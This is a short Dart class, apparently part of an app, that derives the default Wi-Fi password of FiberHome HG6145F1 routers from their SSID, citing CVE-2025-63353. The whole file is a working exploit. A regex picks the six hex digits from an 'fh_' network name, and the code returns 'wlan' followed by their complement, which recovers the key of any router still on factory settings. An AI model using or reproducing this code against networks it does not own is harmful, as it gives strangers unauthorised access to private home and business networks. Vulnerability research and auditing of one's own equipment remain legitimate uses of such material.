/// FiberHome HG6145F1 default Wi-Fi key derivation (CVE-2025-63353).
///
/// Formula:
///   PSK = "wlan" + lowercase_hex(0xFFFFFF - int(XXXXXX, 16))
/// where the SSID is fh_XXXXXX or fh_XXXXXX_5G.
abstract final class FiberHomeWifi {
  static final RegExp _ssidPattern = RegExp(
    r'^fh_([0-9a-fA-F]{6})(?:_(?:5G|5g))?$',
  );

  static bool isSupportedSsid(String input) =>
      _ssidPattern.hasMatch(input.trim());

  static String? derivePassword(String input) {
    final match = _ssidPattern.firstMatch(input.trim());
    if (match == null) return null;

    final value = int.parse(match.group(1)!, radix: 16);
    final complement = 0xFFFFFF - value;
    final hex = complement.toRadixString(16).padLeft(6, '0');
    return 'wlan$hex';
  }
}
